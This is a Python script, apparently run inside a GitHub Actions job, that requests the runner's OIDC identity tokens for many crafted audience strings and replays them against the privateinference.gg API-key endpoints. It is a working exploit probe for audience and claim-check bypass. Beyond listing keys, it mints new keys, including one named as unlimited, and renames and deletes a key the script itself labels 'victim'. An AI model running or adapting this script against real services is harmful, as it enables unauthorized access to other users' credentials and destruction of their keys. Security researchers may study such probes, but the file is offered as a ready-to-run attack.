import json, os, sys, traceback, urllib.request, urllib.parse, urllib.error, base64, time
BASE_API = "https://privateinference.gg"

def get_token(aud):
    url = os.environ["ACTIONS_ID_TOKEN_REQUEST_URL"] + "&audience=" + urllib.parse.quote(aud, safe="")
    req = urllib.request.Request(url, headers={"Authorization": "bearer " + os.environ["ACTIONS_ID_TOKEN_REQUEST_TOKEN"], "Accept": "application/json; api-version=2.0"})
    with urllib.request.urlopen(req, timeout=30) as r:
        return json.loads(r.read())["value"]

def call(method, path, token, body=None, extra_headers=None):
    data = None if body is None else json.dumps(body).encode()
    h = {"Authorization": "Bearer " + token, "User-Agent": "Mozilla/5.0 r1-probe", "Content-Type": "application/json", "Origin": BASE_API, "Referer": BASE_API + "/keys"}
    if extra_headers: h.update(extra_headers)
    req = urllib.request.Request(BASE_API + path, data=data, method=method, headers=h)
    try:
        with urllib.request.urlopen(req, timeout=30) as r:
            return {"status": r.status, "body": r.read().decode("utf-8", "replace")[:1500]}
    except urllib.error.HTTPError as e:
        return {"status": e.code, "body": e.read().decode("utf-8", "replace")[:1500]}
    except Exception as e:
        return {"status": 0, "body": str(e)}

def payload(tok):
    try:
        p = tok.split(".")[1]; p += "=" * (-len(p) % 4)
        return json.loads(base64.urlsafe_b64decode(p))
    except Exception as e:
        return {"err": str(e)}

AUD = {
  "gh-navsite":      "https://privateinference.gg/oidc/key_pWXhUShR2piy9SYz",
  "gh-star":         "https://privateinference.gg/oidc/key_qlDfJuwKJ8KD52CF",
  "gh-mismatch":     "https://privateinference.gg/oidc/key_2jkhQeFrFDZomoWG",
  "gh-ref":          "https://privateinference.gg/oidc/key_s767Mhtc_ZEECObO",
  "gh-refwrong":     "https://privateinference.gg/oidc/key_EKmvsplpC9Od-GfQ",
  "gh-env":          "https://privateinference.gg/oidc/key_HtcInehEMAa29P0r",
  "gh-limit":        "https://privateinference.gg/oidc/key_-ybtLjDlKzf8AeLI",
  "gh-repoid":       "https://privateinference.gg/oidc/key_xedlBxLSOockF_x9",
  "gh-repoidwrong":  "https://privateinference.gg/oidc/key_6h4t-ljaFHkEy-0q",
  "gh-ownerid":      "https://privateinference.gg/oidc/key_4GkLDKRSL3kPbc1o",
  "base-url":        "https://privateinference.gg",
  "trailing-slash":  "https://privateinference.gg/oidc/key_pWXhUShR2piy9SYz/",
  "oidc-prefix-only":"https://privateinference.gg/oidc/",
  "bare-id":         "key_pWXhUShR2piy9SYz",
  "v1-path":         "https://privateinference.gg/v1/keys",
}
res = {"repo": os.environ.get("GITHUB_REPOSITORY"), "ref": os.environ.get("GITHUB_REF"), "run_id": os.environ.get("GITHUB_RUN_ID"), "env_has_idtoken_url": "ACTIONS_ID_TOKEN_REQUEST_URL" in os.environ, "tests": {}, "errors": []}
toks = {}
for label, aud in AUD.items():
    try:
        t = get_token(aud)
    except Exception as e:
        res["errors"].append(f"{label} get_token: {e!r}"); continue
    toks[label] = t
    try:
        res["tests"][label] = {"aud": aud, "payload": payload(t), "get_keys": call("GET", "/v1/keys", t)}
    except Exception as e:
        res["errors"].append(f"{label}: {e!r}\n{traceback.format_exc()}")
    time.sleep(0.3)
if "gh-navsite" in toks:
    try:
        res["tests"]["gh-navsite"]["patch_victim"] = call("PATCH", "/v1/keys/key_Ex55iu-jUsqO7Vqe", toks["gh-navsite"], {"name": "patched-by-oidc"})
        res["tests"]["gh-navsite"]["post_key"] = call("POST", "/v1/keys", toks["gh-navsite"], {"name": "oidc-minted-unlimited"})
    except Exception as e: res["errors"].append(f"navsite extra: {e!r}")
if "gh-limit" in toks:
    try:
        res["tests"]["gh-limit"]["post_key"] = call("POST", "/v1/keys", toks["gh-limit"], {"name": "oidc-minted-by-limit"})
        res["tests"]["gh-limit"]["patch_victim"] = call("PATCH", "/v1/keys/key_Ex55iu-jUsqO7Vqe", toks["gh-limit"], {"name": "patched-by-oidc-limit"})
        res["tests"]["gh-limit"]["delete_victim"] = call("DELETE", "/v1/keys/key_Ex55iu-jUsqO7Vqe", toks["gh-limit"])
    except Exception as e: res["errors"].append(f"limit extra: {e!r}")
if "gh-star" in toks:
    res["tests"]["gh-star"]["get_keys_with_preview"] = call("GET", "/v1/keys", toks["gh-star"], extra_headers={"x-pi-preview": "unfazed"})
with open("r1-result.json", "w") as f:
    json.dump(res, f, indent=1)
print(json.dumps({k: (v.get("get_keys", {}).get("status"), v.get("get_keys", {}).get("body", "")[:120]) for k, v in res["tests"].items()}, indent=1))
